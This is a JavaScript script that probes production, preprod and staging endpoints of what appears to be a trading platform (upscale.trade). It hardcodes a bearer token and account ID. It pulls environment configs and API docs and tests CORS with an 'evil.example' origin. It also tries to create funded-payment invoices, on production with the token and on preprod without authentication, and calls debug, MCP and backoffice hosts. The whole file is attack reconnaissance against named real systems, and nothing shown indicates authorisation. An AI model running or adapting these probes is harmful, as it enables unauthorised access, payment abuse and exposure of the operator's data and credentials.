const A_TOK='eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiI5NTJlZGEwMy1hMmM4LTQ4ZWUtOTcwNS1jMDU5ODc4MjQ1YTkiLCJwdXJwb3NlIjoiYWNjZXNzIiwiaWF0IjoxNzk2NzM5Mzc4LCJleHAiOjE3OTY4MjU3Nzh9.wlK_r5jSYT4mWx9U30YR6iJ-eCm0lwsxPmnJLKek06jIsyzZrCEkwGBvZ0JLngmEGQzqRV3lJJz7_FqokDQMzXJav7TxPrec2LmpUNuB7cXc8ffYfDB8lF73I7USGCV2hipWOjqiW7bhYd8viWQsegou294w_4U5X_yPtzaBdUJ7YPOQRjAzOJ5Nssla0rLP4_pEx4ml5pOBtB0n81lGVUP9-udE793E-f9W1o_tOzN-c74y28sjw0GdoC5Fr0kYoIJcyJxPgA5SqGRYzkD41ZWo7VaF9U3r0NA6g9SOhIfzIUF9xPDiyhH1Sxw0GLQBUTIp4Lco0MkJyCA9blfv_A', A_ACC='11c226dd-c6ae-4f58-ad10-1dc601566308';
const out=[];
async function req(tag,url,opt={}){try{const r=await fetch(url,opt);const t=await r.text();out.push(['PROBE',tag,r.status,t.length,JSON.stringify(Object.fromEntries([...r.headers].filter(([k])=>['access-control-allow-origin','access-control-allow-credentials','content-type','server','location'].includes(k)))),t.slice(0,180).replace(/\n/g,' ')].join(' | '));}catch(e){out.push(['PROBE',tag,'ERR',String(e).slice(0,120)].join(' | '));}}
(async()=>{
 const J={headers:{'user-agent':'Mozilla/5.0','content-type':'application/json'}};
 const A={headers:{'user-agent':'Mozilla/5.0','authorization':'Bearer '+A_TOK}};
 const AJ={headers:{'user-agent':'Mozilla/5.0','authorization':'Bearer '+A_TOK,'content-type':'application/json'}};
 await req('pre_env','https://app-preprod.upscale.trade/env-config.js');
 await req('pre_config','https://api-preprod.upscale.trade/config');
 await req('pre_openapi','https://api-preprod.upscale.trade/api-docs-json');
 await req('pre_cors','https://api-preprod.upscale.trade/config',{method:'OPTIONS',headers:{'user-agent':'Mozilla/5.0','origin':'https://evil.example','access-control-request-method':'GET'}});
 await req('prod_cors','https://app.upscale.trade/api/config',{method:'OPTIONS',headers:{'user-agent':'Mozilla/5.0','origin':'https://evil.example','access-control-request-method':'GET'}});
 await req('prod_funded_invoice','https://app.upscale.trade/api/invoices',{method:'POST',headers:{...AJ.headers},body:JSON.stringify({provider:'base_pay',currency:'USD',invoiceType:'funded_payment',payload:{accountId:A_ACC}})});
 await req('prod_funded_get','https://app.upscale.trade/api/accounts/'+A_ACC+'/funded-payment',A);
 await req('pre_funded_invoice_noauth','https://app-preprod.upscale.trade/api/invoices',{method:'POST',headers:{...J.headers},body:JSON.stringify({provider:'base_pay',currency:'USD',invoiceType:'funded_payment',payload:{accountId:A_ACC}})});
 await req('pre_funded_get_noauth','https://app-preprod.upscale.trade/api/accounts/'+A_ACC+'/funded-payment');
 await req('pre_testpush','https://app-preprod.upscale.trade/api/notifications/debug/test-push',{method:'POST',headers:{...J.headers},body:'{}'});
 await req('pre_x402','https://api-preprod.upscale.trade/x402');
 await req('pre_mcp','https://mcp-preprod.upscale.trade/');
 await req('stage_env','https://app.upscale.stormtrade.dev/env-config.js');
 await req('stage_config','https://app.upscale.stormtrade.dev/api/config');
 await req('pre_backoffice','https://backoffice-preprod.upscale.trade/');
 console.log(out.join('\n'));
})();
